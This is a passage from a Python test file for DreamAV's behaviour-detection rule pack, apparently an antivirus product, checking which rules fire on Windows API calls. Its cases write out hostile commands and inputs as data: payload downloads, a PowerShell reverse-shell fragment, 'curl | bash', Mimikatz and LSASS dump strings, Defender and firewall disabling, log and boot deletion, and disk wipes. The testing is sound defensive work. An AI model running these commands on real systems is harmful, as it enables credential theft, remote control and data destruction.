        ("WinHttpConnect",
         {"image": TOOLS_APP, "network_host": "10.0.0.9", "network_port": 21},
         "dreamav.api.command_and_control.connect_legacy_cleartext_port"),
        ("URLDownloadToFileW",
         {"url": "http://45.77.1.2/a.ps1", "file_path": r"C:\Users\Public\a.ps1"},
         "dreamav.api.execution.download_script_severe_caller"),
        ("URLDownloadToFileW",
         {"image": TOOLS_APP, "url": "http://45.77.1.2/invoice.pdf.exe",
          "file_path": r"C:\Users\Public\invoice.pdf.exe"},
         "dreamav.api.execution.download_url_double_extension"),
        ("URLDownloadToFileW",
         {"image": TOOLS_APP, "url": "https://xn--paypa1-6ve.com/a.bin",
          "file_path": r"C:\Users\Public\a.bin"},
         "dreamav.api.command_and_control.download_url_punycode"),
        ("URLDownloadToFileW",
         {"image": TOOLS_APP, "url": "http://45.77.1.2:8081/a.bin",
          "file_path": r"C:\Users\Public\a.bin"},
         "dreamav.api.command_and_control.download_url_nonstandard_port"),
        ("URLDownloadToFileW",
         {"image": TOOLS_APP, "url": "http://45.77.1.2/a.exe",
          "file_path": r"C:\$Recycle.Bin\S-1-5-21\a.exe"},
         "dreamav.api.execution.download_to_recycle"),
        ("URLDownloadToFileW",
         {"image": TOOLS_APP, "url": "http://45.77.1.2/a.exe",
          "file_path": r"C:\ProgramData\payload.exe"},
         "dreamav.api.execution.download_to_programdata_root"),
        ("URLDownloadToFileW",
         {"image": TOOLS_APP, "url": "http://45.77.1.2/a.exe",
          "file_path": r"C:\Users\Alice\payload.exe"},
         "dreamav.api.execution.download_to_user_root"),
        ("URLDownloadToFileW",
         {"image": TOOLS_APP, "url": r"\\fileserver\share\a.exe",
          "file_path": r"C:\Users\Public\a.exe"},
         "dreamav.api.lateral_movement.download_url_unc_share"),
        # 管道/模块/文件/钩子/凭据/令牌
        ("CreateFileW", {"pipe_name": r"\\.\pipe\efsrpc"},
         "dreamav.api.lateral_movement.pipe_open_efsrpc_suspicious"),
        ("CreateNamedPipeW", {"image": TOOLS_APP, "pipe_name": r"\\.\pipe\drsuapi"},
         "dreamav.api.lateral_movement.pipe_create_drsuapi_untrusted"),
        ("LdrLoadDll", {"module": r"\\fileserver\share\evil.dll"},
         "dreamav.api.persistence.module_load_unc_path"),
        ("LdrLoadDll",
         {"image": r"C:\Windows\explorer.exe", "module": r"C:\Users\Public\evil.dll"},
         "dreamav.api.defense_evasion.module_load_explorer_suspicious"),
        ("LdrLoadDll",
         {"image": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
          "module": r"C:\Users\Public\evil.dll"},
         "dreamav.api.defense_evasion.module_load_browser_office_suspicious"),
        ("DeleteFileW", {"file_path": r"C:\Boot\BCD"},
         "dreamav.api.impact.delete_bcd_store"),
        ("DeleteFileW",
         {"file_path": r"C:\Windows\System32\winevt\Logs\Security.evtx"},
         "dreamav.api.defense_evasion.delete_event_log_files"),
        ("MoveFileExW",
         {"file_path": r"C:\Windows\System32\notepad.exe",
          "file_target": r"C:\Users\Public\notepad.exe"},
         "dreamav.api.impact.move_system32_to_public"),
        ("DeleteFileW",
         {"file_path": r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe"},
         "dreamav.api.defense_tamper.delete_defender_files"),
        ("SetWindowsHookExW",
         {"image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
          "hook_id": 13, "thread_id": 0, "module": r"C:\Program Files\Vendor\a.dll"},
         "dreamav.api.defense_evasion.hook_global_script_host"),
        ("AdjustTokenPrivileges", {"privilege_mask": 0x1F, "target_pid": 1000},
         "dreamav.api.privilege_escalation.token_privilege_severe_caller"),
        ("AdjustTokenPrivileges",
         {"image": TOOLS_APP, "privilege_mask": 0x1F, "privilege_count": 6, "target_pid": 1000},
         "dreamav.api.privilege_escalation.token_privilege_many_any"),
        ("CryptUnprotectData", {"size": 1024},
         "dreamav.api.credential_access.dpapi_severe_caller"),
        ("CreateProcessW", {"command_line": "vssadmin.exe list shadows"},
         "dreamav.api.discovery.cmd_vssadmin_list_high_risk"),
    ],
)
def test_rulepack_matches_second_wave_behaviors(api: str, kwargs: dict[str, Any],
                                                expected: str):
    matched = _matched(_ctx(api, **kwargs))
    assert expected in matched, sorted(matched)


@pytest.mark.parametrize(
    ("api", "kwargs"),
    [
        # AppData 下的数据库客户端连接数据库端口：仅普通业务行为，不应触发任何规则。
        ("WinHttpConnect",
         {"image": APPDATA_APP, "network_host": "10.0.0.9", "network_port": 3306}),
        # 用户正常使用 curl 下载到 Downloads 目录。
        ("CreateProcessW",
         {"image": APPDATA_APP,
          "command_line": "curl.exe -o C:\\Users\\Alice\\Downloads\\setup.exe "
                          "https://vendor.example/setup.exe"}),
        # 按用户安装应用的 COM 组件指向自身 AppData 目录。
        ("RegSetValueExW",
         {"image": APPDATA_APP,
          "registry_path": (r"HKCU\Software\Classes\CLSID\{11111111-2222-3333-4444-555555555555}"
                            r"\InProcServer32"),
          "value_data": r"C:\Users\Alice\AppData\Local\Programs\Vendor\app.dll"}),
        # 系统服务由可信安装程序更新到 Program Files，不触发 ImagePath 可疑路径规则。
        ("RegSetValueExW",
         {"image": PROGRAM_FILES_APP,
          "registry_path": r"HKLM\SYSTEM\CurrentControlSet\Services\VendorSvc",
          "value_name": "ImagePath", "value_data": r"C:\Program Files\Vendor\App\app.exe"}),
        # 浏览器从自身 AppData 加载扩展模块属于正常行为。
        ("LdrLoadDll",
         {"image": r"C:\Program Files\Google\Chrome\Application\chrome.exe",
          "module": r"C:\Users\Alice\AppData\Local\Google\Chrome\User Data\Ext\helper.dll"}),
        # explorer 从 AppData 加载 Shell 扩展属于正常行为。
        ("LdrLoadDll",
         {"image": r"C:\Windows\explorer.exe",
          "module": r"C:\Users\Alice\AppData\Local\Vendor\shell.dll"}),
        # 用户正常 vssadmin 列出卷影副本（非高风险目录）。
        ("CreateProcessW",
         {"image": PROGRAM_FILES_APP, "command_line": "vssadmin.exe list shadows"}),
    ],
)
def test_rulepack_second_wave_false_positive_guards(api: str, kwargs: dict[str, Any]):
    matched = _matched(_ctx(api, **kwargs))
    assert matched == set(), sorted(matched)


def test_rulepack_new_status_rules_do_not_match_normal_system_calls():
    assert _matched(_ctx("CreateProcessW",
                         image=r"C:\Windows\System32\svchost.exe",
                         command_line="svchost.exe -k netsvcs -p")) == set()
    assert _matched(_ctx("OpenProcess",
                         image=PROGRAM_FILES_APP,
                         target_image=r"C:\Windows\System32\lsass.exe",
                         desired_access=0x1FFFFF)) == set()
    assert _matched(_ctx("NtLoadDriver",
                         image=r"C:\Windows\System32\services.exe",
                         driver_service="wdfilter",
                         driver_path=r"C:\Windows\System32\drivers\WdFilter.sys")) == set()


# ---------------------------------------------------------------------------
# Third-wave rule coverage (rulepack 1.2.0)

LSASS = r"C:\Windows\System32\lsass.exe"
CHROME = r"C:\Program Files\Google\Chrome\Application\chrome.exe"
SVCHOST = r"C:\Windows\System32\svchost.exe"


@pytest.mark.parametrize(
    ("api", "kwargs", "expected"),
    [
        # 11.1 进程/线程/令牌/句柄
        ("OpenProcess",
         {"image": APPDATA_APP, "target_image": LSASS, "desired_access": 0x0010},
         "dreamav.api.credential_access.open_lsass_vm_read_appdata"),
        ("OpenProcess",
         {"image": APPDATA_APP, "target_image": r"C:\Windows\explorer.exe",
          "desired_access": 0x0008},
         "dreamav.api.memory_injection.open_system_process_appdata_write"),
        ("OpenProcess",
         {"target_image": CHROME, "desired_access": 0x0010},
         "dreamav.api.credential_access.open_browser_vm_read_suspicious"),
        ("OpenProcess",
         {"image": APPDATA_APP, "target_image": CHROME, "desired_access": 0x0010},
         "dreamav.api.credential_access.open_browser_vm_read_appdata"),
        ("NtMapViewOfSection",
         {"target_image": LSASS},
         "dreamav.api.credential_access.mapview_lsass_sensitive"),
        ("NtMapViewOfSection",
         {"target_image": r"C:\Windows\explorer.exe"},
         "dreamav.api.memory_injection.mapview_security_core_high_risk"),
        ("NtSetInformationProcess", {"information_class": 8},
         "dreamav.api.defense_evasion.evasion_process_exception_port_suspicious"),
        ("NtSetInformationProcess", {"information_class": 9},
         "dreamav.api.privilege_escalation.evasion_process_access_token_untrusted"),
        ("NtSetInformationThread", {"information_class": 5},
         "dreamav.api.privilege_escalation.evasion_thread_impersonation_token_high_risk"),
        ("NtSetInformationProcess", {"information_class": 23},
         "dreamav.api.defense_evasion.evasion_process_device_map_high_risk"),
        ("CreateProcessW", {"creation_flags": 0x00000004},
         "dreamav.api.memory_injection.create_process_suspended_severe"),
        ("CreateProcessW", {"creation_flags": 0x00000002},
         "dreamav.api.memory_injection.create_process_debug_severe"),
        ("OpenThreadToken", {"target_image": SVCHOST},
         "dreamav.api.credential_access.open_thread_token_sensitive_high_risk"),
        ("LogonUserW", {},
         "dreamav.api.privilege_escalation.logon_user_high_risk"),
        ("LogonUserW",
         {"image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"},
         "dreamav.api.privilege_escalation.logon_user_script_host"),
        ("OpenProcessToken", {"target_image": SVCHOST},
         "dreamav.api.credential_access.open_process_token_sensitive_high_risk"),
        ("OpenProcessToken", {"image": APPDATA_APP, "target_image": LSASS},
         "dreamav.api.credential_access.open_process_token_lsass_appdata"),
        ("DuplicateToken", {},
         "dreamav.api.privilege_escalation.duplicate_token_plain_high_risk"),
        # 11.2 命令行/LOLBin
        ("CreateProcessW",
         {"command_line": 'powershell.exe -c "sekurlsa::logonpasswords"'},
         "dreamav.api.credential_access.cmd_powershell_mimikatz_keywords"),
        ("CreateProcessW",
         {"command_line": 'powershell.exe -c "MiniDumpWriteDump lsass"'},
         "dreamav.api.credential_access.cmd_powershell_minidump_lsass"),
        ("CreateProcessW",
         {"command_line": r"rundll32.exe \\fileserver\share\evil.dll,Start"},
         "dreamav.api.execution.cmd_rundll32_unc_path"),
        ("CreateProcessW",
         {"command_line": r"regsvr32.exe \\fileserver\share\evil.dll"},
         "dreamav.api.execution.cmd_regsvr32_unc_path"),
        ("CreateProcessW",
         {"command_line": r"mshta.exe C:\Users\Public\evil.hta"},
         "dreamav.api.execution.cmd_mshta_severe_path"),
        ("CreateProcessW",
         {"command_line": r"wscript.exe \\fileserver\share\a.vbs"},
         "dreamav.api.execution.cmd_wscript_severe_path"),
        ("CreateProcessW",
         {"command_line": r"rundll32.exe C:\Users\Public\evil.dll,Start"},
         "dreamav.api.execution.cmd_rundll32_severe_path"),
        ("CreateProcessW",
         {"command_line": "schtasks.exe /create /tn Updater /tr powershell.exe -enc AAA"},
         "dreamav.api.persistence.cmd_schtasks_high_risk_create"),
        ("CreateProcessW",
         {"command_line": r'reg.exe add "HKLM\SOFTWARE\Microsoft\Windows Defender" /v DisableAntiSpyware /d 1'},
         "dreamav.api.defense_evasion.cmd_reg_add_disable_security"),
        ("CreateProcessW",
         {"command_line": r"sc.exe create EvilDrv type= kernel binPath= C:\Users\Public\evil.sys"},
         "dreamav.api.rootkit.cmd_sc_create_driver_suspicious"),
        ("CreateProcessW",
         {"command_line": "dism.exe /Disable-Feature /FeatureName:Windows-Defender /Remove"},
         "dreamav.api.defense_evasion.cmd_dism_disable_defender"),
        ("CreateProcessW",
         {"command_line": "wusa.exe /uninstall /kb:2267602"},
         "dreamav.api.defense_evasion.cmd_wusa_uninstall_defender"),
        ("CreateProcessW",
         {"command_line": r"diskpart.exe /s C:\Users\Public\disk.txt"},
         "dreamav.api.impact.cmd_diskpart_script_suspicious"),
        ("CreateProcessW",
         {"command_line": "net.exe user hacker P@ss /add"},
         "dreamav.api.persistence.cmd_net_user_add_high_risk"),
        ("CreateProcessW",
         {"command_line": "net.exe localgroup administrators hacker /add"},
         "dreamav.api.privilege_escalation.cmd_net_localgroup_add_high_risk"),
        ("CreateProcessW",
         {"command_line": "netsh.exe advfirewall set currentprofile state off"},
         "dreamav.api.defense_evasion.cmd_netsh_firewall_disable"),
        ("CreateProcessW",
         {"image": r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
          "command_line": "cmd.exe /c powershell.exe -enc AAA"},
         "dreamav.api.execution.cmd_office_child_lolbin"),
        ("CreateProcessW",
         {"image": r"C:\Windows\System32\mshta.exe",
          "command_line": "cmd.exe /c calc.exe"},
         "dreamav.api.execution.cmd_mshta_child_shell"),
        ("CreateProcessW",
         {"command_line": r"powershell.exe -File C:\Users\Public\a.ps1"},
         "dreamav.api.execution.cmd_powershell_public_script"),
        ("CreateProcessW",
         {"command_line": r"icacls.exe C:\Windows\System32 /grant Everyone:F"},
         "dreamav.api.defense_tamper.cmd_icacls_windows_dir_everyone"),
        # 11.3 注册表
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SYSTEM\CurrentControlSet\Control\Lsa",
          "value_name": "RunAsPPL", "value_data": "0"},
         "dreamav.api.defense_tamper.reg_lsa_runasppl_disable"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\Evil",
          "value_name": "DllName", "value_data": r"C:\Users\Public\evil.dll"},
         "dreamav.api.persistence.reg_winlogon_notify_suspicious"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\Evil",
          "value_name": "DllName", "value_data": r"C:\Program Files\Vendor\a.dll"},
         "dreamav.api.persistence.reg_winlogon_notify_untrusted"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\victim.exe\SilentProcessExit",
          "value_name": "MonitorProcess", "value_data": r"C:\Users\Public\evil.exe"},
         "dreamav.api.persistence.reg_ifeo_silent_process_exit"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Classes\*\shellex\ContextMenuHandlers\Evil",
          "value_name": "", "value_data": "{11111111-2222-3333-4444-555555555555}"},
         "dreamav.api.persistence.reg_context_menu_handler_severe_caller"),
        ("RegSetValueExW",
         {"registry_path": r"HKCR\Interface\{11111111-2222-3333-4444-555555555555}\ProxyStubClsid32",
          "value_name": "", "value_data": "{11111111-2222-3333-4444-555555555555}"},
         "dreamav.api.persistence.reg_com_interface_proxy_high_risk"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System",
          "value_name": "PromptOnSecureDesktop", "value_data": "0"},
         "dreamav.api.privilege_escalation.reg_secure_desktop_disable"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System",
          "value_name": "ConsentPromptBehaviorAdmin", "value_data": "2"},
         "dreamav.api.privilege_escalation.reg_consent_prompt_admin_weak"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System",
          "value_name": "LocalAccountTokenFilterPolicy", "value_data": "1"},
         "dreamav.api.privilege_escalation.reg_local_account_token_filter"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SYSTEM\CurrentControlSet\Control\Print\Environments\Windows x64\Print Processors\Evil",
          "value_name": "Driver", "value_data": r"C:\Users\Public\evil.dll"},
         "dreamav.api.persistence.reg_print_processor_driver_suspicious"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs",
          "value_name": "evil", "value_data": r"C:\Users\Public\evil.dll"},
         "dreamav.api.persistence.reg_knowndlls_write_suspicious"),
        # 11.4 启动文件/驱动/服务
        ("MoveFileExW",
         {"file_path": r"C:\EFI\Microsoft\Boot\bootmgfw.efi",
          "file_target": r"C:\Users\Public\bootmgfw.efi"},
         "dreamav.api.impact.move_efi_bootloaders"),
        ("MoveFileExW",
         {"file_path": r"C:\Recovery\WindowsRE\WinRE.wim",
          "file_target": r"C:\Users\Public\WinRE.wim"},
         "dreamav.api.impact.move_winre_image"),
        ("NtLoadDriver",
         {"driver_service": "EvilDrv", "driver_path": r"\\fileserver\share\evil.sys"},
         "dreamav.api.rootkit.driver_load_unc_path"),
        ("CreateServiceW",
         {"service_action": "create", "service_name": "EvilSvc",
          "service_binary": r"\\fileserver\share\svc.exe"},
         "dreamav.api.service.service_create_unc_binary"),
        ("ChangeServiceConfigW",
         {"service_action": "config", "service_name": "EvilSvc",
          "service_binary": r"\\fileserver\share\svc.exe"},
         "dreamav.api.service.service_config_unc_binary"),
        ("ChangeServiceConfigW",
         {"service_action": "config", "service_name": "EvilSvc",
          "service_binary": r"C:\$Recycle.Bin\S-1-5-21\evil.exe"},
         "dreamav.api.service.service_config_recycle_binary"),
        ("CreateServiceW",
         {"service_action": "create", "service_name": "WinDefendHelper",
          "service_binary": r"C:\Program Files\Vendor\a.exe"},
         "dreamav.api.defense_tamper.service_create_security_name_impersonation"),
        # 11.5 网络
        ("WinHttpConnect", {"network_host": "45.77.1.2", "network_port": 1234},
         "dreamav.api.command_and_control.connect_reverse_shell_port_suspicious"),
        ("WinHttpConnect",
         {"image": TOOLS_APP, "network_host": "45.77.1.2", "network_port": 1234},
         "dreamav.api.command_and_control.connect_reverse_shell_port_alert"),
        ("WinHttpConnect", {"network_host": "8.8.8.8", "network_port": 53},
         "dreamav.api.command_and_control.connect_dns_port_suspicious"),
        ("WinHttpConnect",
         {"image": TOOLS_APP, "network_host": "8.8.8.8", "network_port": 53},
         "dreamav.api.command_and_control.connect_dns_port_alert"),
        ("WinHttpConnect", {"network_host": "10.0.0.5", "network_port": 389},
         "dreamav.api.credential_access.connect_directory_service_port_suspicious"),
        ("WinHttpConnect",
         {"image": TOOLS_APP, "network_host": "10.0.0.5", "network_port": 389},
         "dreamav.api.discovery.connect_directory_service_port_alert"),
        ("WinHttpConnect", {"network_host": "10.0.0.5", "network_port": 135},
         "dreamav.api.lateral_movement.connect_rpc_endpoint_mapper_suspicious"),
        ("WinHttpConnect",
         {"image": TOOLS_APP, "network_host": "10.0.0.5", "network_port": 135},
         "dreamav.api.lateral_movement.connect_rpc_endpoint_mapper_alert"),
        ("URLDownloadToFileW",
         {"url": "https://evil.xyz/payload.exe", "file_path": r"C:\Users\Public\a.exe"},
         "dreamav.api.command_and_control.download_url_free_tld_suspicious"),
        ("URLDownloadToFileW",
         {"image": TOOLS_APP, "url": "https://evil.xyz/payload.exe",
          "file_path": r"C:\Users\Public\a.exe"},
         "dreamav.api.command_and_control.download_url_free_tld_alert"),
        ("URLDownloadToFileW",
         {"url": "ftp://45.77.1.2/a.exe", "file_path": r"C:\Users\Public\a.exe"},
         "dreamav.api.command_and_control.download_url_ftp_suspicious"),
        ("URLDownloadToFileW",
         {"image": TOOLS_APP, "url": "http://user:pass@45.77.1.2/a.bin",
          "file_path": r"C:\Users\Public\a.bin"},
         "dreamav.api.command_and_control.download_url_embedded_credentials"),
        ("URLDownloadToFileW",
         {"image": TOOLS_APP, "url": "http://45.77.1.2/%252e%252e/a.exe",
          "file_path": r"C:\Users\Public\a.exe"},
         "dreamav.api.command_and_control.download_url_double_encoded"),
        ("URLDownloadToFileW",
         {"image": TOOLS_APP, "url": "http://45.77.1.2/a.exe",
          "file_path": r"\\fileserver\share\a.exe"},
         "dreamav.api.lateral_movement.download_to_unc_destination"),
        ("URLDownloadToFileW",
         {"image": TOOLS_APP, "url": "http://2130706433/a.exe",
          "file_path": r"C:\Users\Public\a.exe"},
         "dreamav.api.command_and_control.download_url_obfuscated_host"),
        # 11.6 侦察/管道/设备
        ("CreateProcessW", {"command_line": "powershell.exe Get-MpComputerStatus"},
         "dreamav.api.discovery.cmd_security_product_enum_high_risk"),
        ("CreateProcessW", {"command_line": "powershell.exe Get-ADUser -Filter *"},
         "dreamav.api.discovery.cmd_ad_recon_high_risk"),
        ("CreateFileW", {"pipe_name": r"\\.\pipe\eventlog"},
         "dreamav.api.lateral_movement.pipe_open_eventlog_suspicious"),
        ("CreateNamedPipeW",
         {"image": TOOLS_APP, "pipe_name": r"\\.\pipe\eventlog"},
         "dreamav.api.lateral_movement.pipe_create_eventlog_untrusted"),
        ("CreateFileW", {"pipe_name": r"\\.\pipe\keysvc"},
         "dreamav.api.lateral_movement.pipe_open_keysvc_suspicious"),
        ("CreateNamedPipeW",
         {"image": TOOLS_APP, "pipe_name": r"\\.\pipe\keysvc"},
         "dreamav.api.lateral_movement.pipe_create_keysvc_untrusted"),
        ("CreateFileW",
         {"operation": "device_open", "file_path": r"\\.\KsecDD"},
         "dreamav.api.credential_access.device_ksecdd_open_untrusted"),
    ],
)
def test_rulepack_matches_third_wave_behaviors(api: str, kwargs: dict[str, Any],
                                               expected: str):
    matched = _matched(_ctx(api, **kwargs))
    assert expected in matched, sorted(matched)


@pytest.mark.parametrize(
    ("api", "kwargs", "unexpected"),
    [
        # 受信目录进程读取 lsass/系统进程属于正常安全软件行为，不触发第三轮阻断。
        ("OpenProcess",
         {"image": PROGRAM_FILES_APP, "target_image": LSASS, "desired_access": 0x0010},
         "dreamav.api.credential_access.open_lsass_vm_read_appdata"),
        ("OpenProcess",
         {"image": PROGRAM_FILES_APP, "target_image": r"C:\Windows\explorer.exe",
          "desired_access": 0x0008},
         "dreamav.api.memory_injection.open_system_process_appdata_write"),
        # AppData 进程连接 LDAP 端口、非 AppData 进程连接 DNS 端口不触发高风险阻断规则。
        ("WinHttpConnect",
         {"image": APPDATA_APP, "network_host": "10.0.0.5", "network_port": 389},
         "dreamav.api.credential_access.connect_directory_service_port_suspicious"),
        ("WinHttpConnect",
         {"image": PROGRAM_FILES_APP, "network_host": "10.0.0.5", "network_port": 53},
         "dreamav.api.command_and_control.connect_dns_port_suspicious"),
        # 受信安装器从 Program Files 注册上下文菜单/写 Winlogon Notify 不触发严重目录阻断。
        ("RegSetValueExW",
         {"image": PROGRAM_FILES_APP,
          "registry_path": r"HKLM\SOFTWARE\Classes\*\shellex\ContextMenuHandlers\Vendor",
          "value_name": "", "value_data": "{11111111-2222-3333-4444-555555555555}"},
         "dreamav.api.persistence.reg_context_menu_handler_severe_caller"),
        ("RegSetValueExW",
         {"image": PROGRAM_FILES_APP,
          "registry_path": r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify\Vendor",
          "value_name": "DllName", "value_data": r"C:\Program Files\Vendor\a.dll"},
         "dreamav.api.persistence.reg_winlogon_notify_untrusted"),
        # 正常 schtasks 查询不触发创建规则；受信进程不触发高风险枚举规则。
        ("CreateProcessW",
         {"image": PROGRAM_FILES_APP, "command_line": "schtasks.exe /query /fo list"},
         "dreamav.api.persistence.cmd_schtasks_high_risk_create"),
        ("CreateProcessW",
         {"image": PROGRAM_FILES_APP, "command_line": "powershell.exe Get-MpComputerStatus"},
         "dreamav.api.discovery.cmd_security_product_enum_high_risk"),
        # 受信 Program Files 进程正常访问命名管道、系统进程访问 KsecDD 不触发规则。
        ("CreateFileW",
         {"image": PROGRAM_FILES_APP, "pipe_name": r"\\.\pipe\eventlog"},
         "dreamav.api.lateral_movement.pipe_open_eventlog_suspicious"),
        ("CreateFileW",
         {"image": r"C:\Windows\System32\lsass.exe", "operation": "device_open",
          "file_path": r"\\.\KsecDD"},
         "dreamav.api.credential_access.device_ksecdd_open_untrusted"),
    ],
)
def test_rulepack_third_wave_false_positive_guards(api: str, kwargs: dict[str, Any],
                                                   unexpected: str):
    assert unexpected not in _matched(_ctx(api, **kwargs))


# ---------------------------------------------------------------------------
# Fourth-wave rule coverage (rulepack 1.3.0)


def test_rulepack_fourth_wave_metadata():
    assert rp.API_RULEPACK_VERSION >= "1.3.0"
    assert len(rp.BUILTIN_API_RULES) >= 677


@pytest.mark.parametrize(
    ("api", "kwargs", "expected"),
    [
        # 12.1 令牌信息类与特权
        ("SetTokenInformation", {"token_information_class": 26},
         "dreamav.api.privilege_escalation.token_info_uiaccess_untrusted"),
        ("SetTokenInformation", {"token_information_class": 25},
         "dreamav.api.privilege_escalation.token_info_integrity_untrusted"),
        ("SetTokenInformation", {"token_information_class": 27},
         "dreamav.api.defense_evasion.token_info_mandatory_policy_untrusted"),
        ("SetTokenInformation", {"token_information_class": 12},
         "dreamav.api.privilege_escalation.token_info_session_untrusted"),
        ("SetTokenInformation", {"token_information_class": 6},
         "dreamav.api.privilege_escalation.token_info_default_dacl_untrusted"),
        ("SetTokenInformation", {"token_information_class": 11},
         "dreamav.api.privilege_escalation.token_info_restricted_sids_untrusted"),
        ("SetTokenInformation", {"token_information_class": 9},
         "dreamav.api.privilege_escalation.token_info_impersonation_level_untrusted"),
        ("SetTokenInformation", {"token_information_class": 17},
         "dreamav.api.defense_evasion.token_info_origin_untrusted"),
        ("AdjustTokenPrivileges", {"privilege_mask": 0x100},
         "dreamav.api.privilege_escalation.token_privilege_restore_high_risk"),
        ("AdjustTokenPrivileges", {"image": TOOLS_APP, "privilege_mask": 0x100},
         "dreamav.api.privilege_escalation.token_privilege_restore_untrusted"),
        ("AdjustTokenPrivileges", {"image": TOOLS_APP, "disable_all": True},
         "dreamav.api.defense_tamper.token_privilege_disable_all_remote"),
        # 12.2 进程/句柄/令牌/原生创建
        ("OpenProcess",
         {"image": APPDATA_APP, "target_image": CHROME, "desired_access": 0x0008},
         "dreamav.api.memory_injection.open_browser_write_access_appdata"),
        ("OpenProcess",
         {"image": APPDATA_APP, "target_image": r"C:\Program Files\DreamAV\dreamav.exe",
          "desired_access": 0x0010},
         "dreamav.api.defense_tamper.open_dreamav_read_access_appdata"),
        ("OpenProcessToken",
         {"image": APPDATA_APP, "target_image": r"C:\Windows\System32\winlogon.exe"},
         "dreamav.api.credential_access.open_process_token_sensitive_appdata"),
        ("CreateProcessAsUserW",
         {"image": r"C:\Windows\System32\cmd.exe", "command_line": "notepad.exe"},
         "dreamav.api.execution.create_as_user_script_host"),
        ("CreateProcessWithTokenW",
         {"image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
          "command_line": "cmd.exe"},
         "dreamav.api.execution.create_with_token_script_host"),
        ("NtCreateUserProcess",
         {"image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
          "command_line": "cmd.exe"},
         "dreamav.api.execution.create_native_process_script_host"),
        # 12.3 命令行高置信度
        ("WinExec", {"command_line": r"C:\Users\Public\a.exe"},
         "dreamav.api.execution.cmd_winexec_severe_target"),
        ("CreateProcessW",
         {"command_line": r"powershell.exe -NoP -OutFile C:\Users\Public\a.exe "
                          r"https://example.com/a.exe"},
         "dreamav.api.command_and_control.cmd_powershell_webrequest_outfile_severe"),
        ("CreateProcessW",
         {"command_line": r"powershell.exe -c \"$c=New-Object Net.Sockets.TcpClient('1.2.3.4',4444);"
                          r"$c.GetStream()\""},
         "dreamav.api.command_and_control.cmd_powershell_tcpclient_high_risk"),
        ("CreateProcessW",
         {"command_line": r'wsl.exe bash -c "curl http://example.com/a.sh | bash"'},
         "dreamav.api.execution.cmd_bash_curl_pipe_shell"),
        ("CreateProcessW", {"command_line": "format.com D: /q"},
         "dreamav.api.impact.cmd_format_high_risk"),
        ("CreateProcessW",
         {"command_line": r'reg.exe delete "HKLM\SOFTWARE\Microsoft\Windows Defender" /f'},
         "dreamav.api.defense_tamper.cmd_reg_delete_security_key"),
        ("CreateProcessW",
         {"command_line": r'reg.exe add "HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions'
                          r'\Paths" /v C:\Users\Public\payloads /f'},
         "dreamav.api.defense_evasion.cmd_reg_add_defender_exclusion"),
        ("CreateProcessW",
         {"command_line": r'reg.exe add "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell'
                          r'\ScriptBlockLogging" /v EnableScriptBlockLogging /t REG_DWORD /d 0 /f'},
         "dreamav.api.defense_evasion.cmd_reg_add_disable_powershell_logging"),
        ("CreateProcessW", {"command_line": "manage-bde.exe -off C:"},
         "dreamav.api.impact.cmd_manage_bde_off_high_risk"),
        ("CreateProcessW", {"command_line": r"cipher.exe /w:C:\\"},
         "dreamav.api.defense_evasion.cmd_cipher_wipe_high_risk"),
        ("CreateProcessW", {"command_line": r"at.exe 23:00 C:\Users\Public\a.exe"},
         "dreamav.api.persistence.cmd_at_exec_severe_path"),
        ("CreateProcessW",
         {"command_line": "powershell.exe Disable-ComputerRestore -Drive C:"},
         "dreamav.api.impact.cmd_disable_computer_restore"),
        ("CreateProcessW",
         {"command_line": r"certutil.exe -addstore root C:\Users\Public\evil.cer"},
         "dreamav.api.defense_evasion.cmd_certutil_addstore_root"),
        # 12.4 注册表防护配置
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\SystemCertificates\Root\Certificates"
                           r"\{11111111-2222-3333-4444-555555555555}", "value_data": "cert"},
         "dreamav.api.defense_evasion.reg_root_cert_install_high_risk"),
        ("RegSetValueExW",
         {"image": TOOLS_APP,
          "registry_path": r"HKLM\SOFTWARE\Microsoft\SystemCertificates\Root\Certificates"
                           r"\{11111111-2222-3333-4444-555555555555}", "value_data": "cert"},
         "dreamav.api.defense_evasion.reg_root_cert_install_alert"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths",
          "value_name": r"C:\Temp", "value_data": r"C:\Temp"},
         "dreamav.api.defense_evasion.reg_defender_exclusions_write"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SYSTEM\CurrentControlSet\Control\DeviceGuard",
          "value_name": "EnableVirtualizationBasedSecurity", "value_data": "0"},
         "dreamav.api.defense_evasion.reg_vbs_hvci_disable"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging",
          "value_name": "EnableScriptBlockLogging", "value_data": "0"},
         "dreamav.api.defense_evasion.reg_powershell_logging_disable"),
        ("RegSetValueExW",
         {"image": TOOLS_APP,
